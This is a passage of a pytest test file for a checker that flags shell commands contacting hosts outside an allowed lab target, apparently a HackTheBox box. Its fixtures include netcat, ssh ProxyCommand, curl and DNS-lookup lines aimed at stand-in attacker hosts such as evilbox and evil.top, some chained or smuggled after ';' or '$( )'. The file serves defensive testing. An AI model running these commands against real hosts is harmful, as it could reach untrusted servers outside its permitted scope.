    ("host -t mx box.htb ns1.evil.top", "ns1.evil.top"),
    ("host box.htb 10.10.11.5", None),
    ("nslookup box.htb", None),
    ("traceroute6 -g evilbox 10.10.11.5", "evilbox"),
    ("nslookup box.htb evilbox", "evilbox"),
    ("host box.htb evilbox", "evilbox"),
    ("sudo host box.htb evilbox", "evilbox"),
    ("sudo -u root host -t mx box.htb evilbox", "evilbox"),
    ("timeout 5 host box.htb evilbox", "evilbox"),
    ("echo hi; host box.htb evilbox", "evilbox"),
    ("x=1 host box.htb evilbox", "evilbox"),
    ("(host box.htb evilbox)", "evilbox"),
    ("ls && nslookup - evilbox", "evilbox"),
    ("if host box.htb evilbox; then echo up; fi", "evilbox"),
    ("echo $(host box.htb evilbox)", "evilbox"),
    ("ls\nhost box.htb evilbox", "evilbox"),
    # `host` as a tcpdump filter primitive or a word of text: no server, only dotted names and addresses count
    ("tcpdump -i eth0 host 10.10.11.5 and port 80", None),
    ("tcpdump host box.htb and port 80", None),
    ("tcpdump -n -c 5 host 10.10.11.5 and not port 22", None),
    ("grep host notes.txt other.txt", None),
    ("echo host a b", None),
    ("x=host box.htb evilbox", None),                                       # an assignment's value is no command
])
def test_tool_options_and_arguments_naming_a_remote_host_are_host_positions(command, host):
    """As the command word, `host`/`nslookup` take any host-shaped word as their server; inside another
    command's arguments, `host` counts only a dotted name or an address."""
    sc = _positions_check()
    for v in (sc.verdict(command, reader=Reader.SCRIPT, env={}), sc.verdict(command)):
        assert (v.host if v else None) == host, (command, v)


def test_a_tool_named_inside_another_commands_arguments_is_read_in_content_alone():
    """Content is read wherever a tool's name stands, so there `host`'s server counts whatever its TLD."""
    sc = _positions_check()
    line = "tcpdump -i eth0 host box.htb ns1.evil.top"
    assert sc.verdict(line, reader=Reader.SCRIPT, env={}) is None
    v = sc.verdict(line)
    assert v is not None and v.host == "ns1.evil.top", v


# A value its command never contacts, each with lines whose same token stands where a contact is.
_NEVER_CONTACTED = (
    # osslsigncode's signature info URL and name; its timestamp URLs are fetched
    ("osslsigncode sign -certs c.pem -key k.pem -n 'App evil.top' -i 'https://www.evil.top/' -in a.exe -out b.exe",
     (("osslsigncode sign -certs c.pem -key k.pem -ts https://www.evil.top/ -in a.exe -out b.exe", "www.evil.top"),
      ("osslsigncode sign -certs c.pem -key k.pem -t http://evilbox/ -in a.exe -out b.exe", "evilbox"),
      ("osslsigncode sign -i https://www.evil.top/ -in a.exe -out b.exe; curl https://www.evil.top/", "www.evil.top"))),
    # a field tshark prints
    ("tshark -r cap.pcap -T fields -e dns.qry.name -e ip.src", (("nc dns.qry.name 53", "dns.qry.name"),)),
    # the file curl keeps or reads its cookies in
    ("curl -s -c craft.jar2 -b craft.jar2 http://10.0.0.1/ && curl --cookie-jar=jar.app http://10.0.0.1/",
     (("curl -c jar.app http://jar.app/", "jar.app"), ("curl -b craft.jar2 craft.jar2/x", "craft.jar2"))),
    # the interface or local address ping sends from, the address netcat binds
    ("ping -c 1 -I eth0.prod 10.0.0.1 && ping -I 192.0.2.5 10.0.0.1",
     (("ping -I eth0.prod eth0.prod", "eth0.prod"), ("ping -I 192.0.2.5 192.0.2.6", "192.0.2.6"))),
    ("nc -s 192.0.2.5 10.0.0.1 80 && ncat --source 192.0.2.5 10.0.0.1 80",
     (("nc -s 192.0.2.5 evilbox 80", "evilbox"), ("nc -s 192.0.2.5 192.0.2.5 80", "192.0.2.5"))),
    # an ssh setting naming a file or a setting of the client; a host or command key stays read
    (("ssh -o IdentityFile=key.app -oUserKnownHostsFile=kh.name -o 'User first.last' 10.0.0.1 id"
      " && scp -o IdentityFile=key.app f 10.0.0.1:/tmp/"),
     (("ssh -o ProxyJump=key.app 10.0.0.1", "key.app"), ("ssh -o ProxyJump=evilbox 10.0.0.1", "evilbox"),
      ("ssh -o HostName=kh.name alias", "kh.name"), ("ssh -o ProxyCommand='nc evilbox 22' 10.0.0.1", "evilbox"),
      ("ssh -o IdentityFile=key.app key.app", "key.app"))),
    # the destination `ip route get` looks up, abbreviated or not
    ("ip route get 203.0.113.5 && ip r g to 203.0.113.6",
     (("ping 203.0.113.5", "203.0.113.5"), ("ip route add 10.0.0.1 via 203.0.113.5", "203.0.113.5"))),
)


@pytest.mark.parametrize(("line", "twins"), _NEVER_CONTACTED)
def test_a_value_its_command_never_contacts_names_no_destination_and_the_same_token_at_a_contact_is_refused(line, twins):
    sc = _box_check()
    for flags in ({"reader": Reader.EXEC}, {"reader": Reader.SCRIPT}):
        assert sc.verdict(line, env={}, **flags) is None, (line, flags)
        for bad, host in twins:
            v = sc.verdict(bad, env={}, **flags)
            assert v is not None and v.host == host, (bad, flags, v)


def test_a_curl_resolver_entry_in_a_traced_value_names_its_host_and_its_address():
    """In a value traced to curl's host position, `--resolve HOST:PORT:ADDRESS` names its host and each address,
    never the entry as one name."""
    sc = _box_check()
    for ok in ('R="--resolve 10.0.0.1:443:10.0.0.1 -k"; curl $R https://10.0.0.1/',
               'R="--resolve=10.0.0.1:443:10.0.0.1"; curl $R https://10.0.0.1/'):
        assert sc.verdict(ok, reader=Reader.EXEC, env={}) is None, ok
    for bad, host in (('R="--resolve 10.0.0.1:443:203.0.113.9"; curl $R https://10.0.0.1/', "203.0.113.9"),
                      ('R="--resolve=evilbox:443:10.0.0.1"; curl $R https://10.0.0.1/', "evilbox"),
                      ('R="--resolve 10.0.0.1:443:10.0.0.1,192.0.2.7"; curl $R https://10.0.0.1/', "192.0.2.7")):
        v = sc.verdict(bad, reader=Reader.EXEC, env={})
        assert v is not None and v.host == host, (bad, v)
